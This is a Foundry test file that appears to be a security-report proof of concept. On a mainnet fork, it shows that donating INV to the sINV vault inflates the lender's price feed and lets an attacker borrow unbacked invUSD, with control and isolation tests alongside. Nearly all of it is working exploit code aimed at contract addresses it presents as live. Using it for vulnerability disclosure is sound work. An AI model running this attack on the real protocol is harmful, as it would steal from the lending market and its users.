// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IERC4626 {
    function asset() external view returns (address);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function convertToAssets(uint256) external view returns (uint256);
    function previewRedeem(uint256) external view returns (uint256);
    function deposit(uint256, address) external returns (uint256);
}

interface IFeed {
    function latestRoundData()
        external
        view
        returns (uint80, int256, uint256, uint256, uint80);
}

interface ILender {
    function adjust(address, int256, int256) external;
    function getCollateralPrice()
        external
        view
        returns (uint256, bool, bool);
    function getFeedPrice() external view returns (uint256, uint256);
    function getDebtOf(address) external view returns (uint256);
    function collateralFactor() external view returns (uint256);
    function minDebt() external view returns (uint256);
    function maxBorrowDeltaBps() external view returns (uint256);
    function freePsmAssets() external view returns (uint256);
    function totalPaidDebt() external view returns (uint256);
    function totalFreeDebt() external view returns (uint256);
    function collateral() external view returns (address);
    function coin() external view returns (address);
    function getSellAmountOut(uint256) external view returns (uint256);
    function sell(uint256, uint256) external returns (uint256);
}

/// @title H1 PoC — plain INV donation to the sINV vault inflates the ERC4626Feed price,
///        letting an attacker borrow invUSD far above the true value of the collateral.
/// @notice Fork-only reproduction. No live mainnet interaction, no real funds.
///         Fork block 26527513 (2026-11-30), RPC https://eth.drpc.org
contract H1PoC is Test {
    address constant INV = 0x41D5D79431A913C4aE7d69a668ecdfE5fF9DFB68;
    address constant SINV = 0x08d23468A467d2bb86FaE0e32F247A26C7E2e994;
    address constant FEED = 0x5221571fb2C1EB20E905110fbAd3A274529f58af;
    address constant LENDER = 0xf8B349dA9244253288f6853835e6582955FD49c9;
    address constant COIN = 0x5377680B5986296AA4F9e684e5315a4F24832e56;
    address constant USDS = 0xdC035D45d973E3EC169d2276DDab16f1e407384F; // PSM asset (USDS, 18dp — NOT USDC; TRIAGE §1.3 mislabeled it)

    uint256 constant FORK_BLOCK = 26527513;

    IERC4626 sinv = IERC4626(SINV);
    IFeed feed = IFeed(FEED);
    ILender lender = ILender(LENDER);
    IERC20 inv = IERC20(INV);
    IERC20 coin = IERC20(COIN);

    function setUp() public {
        vm.createSelectFork("https://eth.drpc.org", FORK_BLOCK);
    }

    function _feedPrice() internal view returns (uint256) {
        (, int256 answer, , , ) = feed.latestRoundData();
        require(answer > 0, "feed price not positive");
        return uint256(answer);
    }

    /// @notice Full attack: mint max sINV the vault depositLimit allows (~45.6% of supply),
    ///         donate 500k INV, borrow at inflated price.
    /// @dev sINV depositLimit() = 428,000 INV total; live totalAssets 232,724 INV, so the most
    ///      an attacker can mint is ~187k shares. Below TRIAGE §1.4's 60.6% profit threshold —
    ///      the mechanism is still fully demonstrable; the cap only strengthens the honest
    ///      "thin live economics" assessment.
    function test_H1_DonationInflatesFeedAndEnablesUnbackedBorrow() public {
        address attacker = makeAddr("attacker");
        deal(INV, attacker, 700_000e18);
        deal(attacker, 10 ether);

        // ---- baseline (fork block state) ----
        uint256 totalAssets0 = sinv.totalAssets();
        uint256 supply0 = sinv.totalSupply();
        uint256 rate0 = sinv.previewRedeem(1e18);
        uint256 price0 = _feedPrice();
        (uint256 lenderPrice0, bool reduceOnly0, bool allowLiq0) = lender
            .getCollateralPrice();
        emit log_named_uint("baseline totalAssets INV", totalAssets0 / 1e18);
        emit log_named_uint("baseline totalSupply sINV", supply0 / 1e18);
        emit log_named_uint("baseline previewRedeem 1 sINV (INV wei)", rate0);
        emit log_named_uint("baseline feed price (USD 1e18)", price0 / 1e10);
        emit log_named_uint("baseline lender price (USD 1e18)", lenderPrice0 / 1e10);
        assertFalse(reduceOnly0, "baseline should not be reduce-only");
        assertTrue(allowLiq0, "baseline liquidations allowed");

        // ---- step 1: attacker mints sINV via plain deposit (max the depositLimit allows) ----
        vm.startPrank(attacker);
        inv.approve(SINV, 195_000e18);
        uint256 shares = sinv.deposit(195_000e18, attacker);
        vm.stopPrank();
        uint256 frac = (shares * 1e18) / (supply0 + shares); // attacker's share of sINV
        emit log_named_uint("attacker sINV shares", shares / 1e18);
        emit log_named_uint("attacker fraction of sINV supply (bps)", frac / 1e14);
        assertGe(frac, 0.40e18, "attacker must hold >=40% of sINV supply");
        assertLe(frac, 0.50e18, "depositLimit caps attacker at ~45.6% of supply");
        // deposit alone must NOT move the price (rate is per-share)
        uint256 priceAfterDeposit = _feedPrice();
        assertApproxEqAbs(
            priceAfterDeposit,
            price0,
            price0 / 1000,
            "deposit alone must not move feed price"
        );

        // ---- step 2: plain INV donation to the sINV vault (no function call, just transfer) ----
        vm.startPrank(attacker);
        inv.transfer(SINV, 500_000e18);
        vm.stopPrank();
        uint256 totalAssets1 = sinv.totalAssets();
        uint256 rate1 = sinv.previewRedeem(1e18);
        uint256 price1 = _feedPrice();
        (uint256 lenderPrice1, bool reduceOnly1, ) = lender.getCollateralPrice();
        emit log_named_uint("after donation totalAssets INV", totalAssets1 / 1e18);
        emit log_named_uint("after donation previewRedeem 1 sINV (INV wei)", rate1);
        emit log_named_uint("after donation feed price (USD 1e18)", price1 / 1e10);
        // donation raises totalAssets 1:1 (deposit 195k + donation 500k)
        assertApproxEqAbs(
            totalAssets1,
            totalAssets0 + 695_000e18,
            1e12,
            "totalAssets must rise 1:1 with deposit+donation"
        );
        // price must jump materially (~x2.17 expected: rate 1.0417 -> ~2.26 INV/sINV)
        assertGt(price1, (price0 * 200) / 100, "feed price must more than double");
        assertFalse(reduceOnly1, "inflated price must NOT trigger reduce-only");
        assertEq(lenderPrice1, price1, "lender price must track inflated feed");

        // ---- step 3: deposit all sINV as collateral, borrow at inflated price ----
        uint256 cf = lender.collateralFactor(); // 6500 = 65%
        uint256 powerInflated = (lenderPrice1 * shares * cf) / 1e18 / 10000;
        uint256 powerTrue = (lenderPrice0 * shares * cf) / 1e18 / 10000;
        uint256 borrowAmt = (powerInflated * 99) / 100; // 1% safety margin
        vm.startPrank(attacker);
        IERC20(address(sinv)).approve(LENDER, shares);
        lender.adjust(attacker, int256(shares), 0); // deposit collateral only
        lender.adjust(attacker, 0, int256(borrowAmt)); // borrow
        vm.stopPrank();
        uint256 borrowed = coin.balanceOf(attacker);
        uint256 debt = lender.getDebtOf(attacker);
        emit log_named_uint("borrowing power at inflated price (invUSD)", powerInflated / 1e18);
        emit log_named_uint("borrowing power at TRUE price (invUSD)", powerTrue / 1e18);
        emit log_named_uint("invUSD actually borrowed", borrowed / 1e18);
        emit log_named_uint("attacker debt on lender", debt / 1e18);
        assertEq(borrowed, borrowAmt, "borrowed invUSD must equal requested amount");
        assertApproxEqAbs(debt, borrowAmt, borrowAmt / 100, "debt must track borrowed");

        // ---- step 4: the unbacked amount ----
        uint256 unbacked = borrowed - powerTrue;
        emit log_named_uint("UNBACKED invUSD borrowed (no true collateral)", unbacked / 1e18);
        assertGt(unbacked, 500_000e18, "unbacked amount must exceed 500,000 invUSD");
        // position is underwater at TRUE prices: debt exceeds true borrowing power
        assertGt(debt, powerTrue, "debt must exceed true borrowing power");

        // ---- step 5: exit-liquidity cap (honest impact bound) ----
        uint256 freePsm = lender.freePsmAssets();
        uint256 coinSupply = coin.totalSupply();
        uint256 sellQuote = lender.getSellAmountOut(borrowed);
        emit log_named_uint("freePsmAssets USDS (exit liquidity)", freePsm / 1e18);
        emit log_named_uint("invUSD Coin totalSupply", coinSupply / 1e18);
        emit log_named_uint("getSellAmountOut(borrowed) USDS", sellQuote / 1e18);
        assertLt(freePsm, borrowed, "PSM exit liquidity is smaller than borrowed amount");
        // prove the exit path works at least up to PSM capacity: sell 100k invUSD
        uint256 usdsBefore = IERC20(USDS).balanceOf(attacker);
        vm.startPrank(attacker);
        coin.approve(LENDER, 100_000e18);
        uint256 soldOut = lender.sell(100_000e18, 0);
        vm.stopPrank();
        uint256 usdsAfter = IERC20(USDS).balanceOf(attacker);
        emit log_named_uint("sold 100k invUSD -> USDS received", soldOut / 1e18);
        assertGt(usdsAfter, usdsBefore, "sell must pay out USDS");
        assertApproxEqAbs(soldOut, 100_000e18, 5_000e18, "sell ~1:1 minus PSM vault rounding");
    }

    /// @notice Control: same deposit + borrow WITHOUT any donation stays within true value,
    ///         and borrowing the inflated amount reverts with "Solvency check failed".
    function test_Control_NoDonation_BorrowLimitedToTrueValue() public {
        address attacker = makeAddr("attacker2");
        deal(INV, attacker, 195_000e18);
        deal(attacker, 10 ether);

        uint256 price0 = _feedPrice();
        vm.startPrank(attacker);
        inv.approve(SINV, 195_000e18);
        uint256 shares = sinv.deposit(195_000e18, attacker);
        vm.stopPrank();
        // deposit alone does not move the price
        assertApproxEqAbs(_feedPrice(), price0, price0 / 1000, "price unchanged by deposit");

        uint256 cf = lender.collateralFactor();
        (uint256 lenderPrice, , ) = lender.getCollateralPrice();
        uint256 powerTrue = (lenderPrice * shares * cf) / 1e18 / 10000;
        emit log_named_uint("control true borrowing power (invUSD)", powerTrue / 1e18);

        vm.startPrank(attacker);
        IERC20(address(sinv)).approve(LENDER, shares);
        lender.adjust(attacker, int256(shares), 0);
        // borrowing 99% of true power succeeds
        lender.adjust(attacker, 0, int256((powerTrue * 99) / 100));
        uint256 borrowed = coin.balanceOf(attacker);
        emit log_named_uint("control borrowed at true price (invUSD)", borrowed / 1e18);
        // borrowing 2x true power reverts
        vm.expectRevert("Solvency check failed");
        lender.adjust(attacker, 0, int256(powerTrue));
        vm.stopPrank();
    }

    /// @notice Isolation: a plain donation alone (no deposit, no borrow) moves the feed price.
    function test_DonationAlone_MovesFeedPrice() public {
        address donor = makeAddr("donor");
        deal(INV, donor, 10_000e18);
        deal(donor, 10 ether);

        uint256 rate0 = sinv.previewRedeem(1e18);
        uint256 price0 = _feedPrice();
        uint256 vaultBal0 = inv.balanceOf(SINV);

        vm.prank(donor);
        inv.transfer(SINV, 10_000e18);

        uint256 rate1 = sinv.previewRedeem(1e18);
        uint256 price1 = _feedPrice();
        uint256 vaultBal1 = inv.balanceOf(SINV);
        emit log_named_uint("donation-only rate before (INV wei)", rate0);
        emit log_named_uint("donation-only rate after (INV wei)", rate1);
        emit log_named_uint("donation-only price before (USD 1e18)", price0 / 1e10);
        emit log_named_uint("donation-only price after (USD 1e18)", price1 / 1e10);
        // donation stays in the vault (not swept) and raises the rate ~ D/supply
        assertEq(vaultBal1 - vaultBal0, 10_000e18, "donation must stay in vault balance");
        assertGt(rate1, (rate0 * 104) / 100, "10k INV donation must lift rate >4%");
        assertGt(price1, (price0 * 104) / 100, "10k INV donation must lift feed >4%");
    }
}
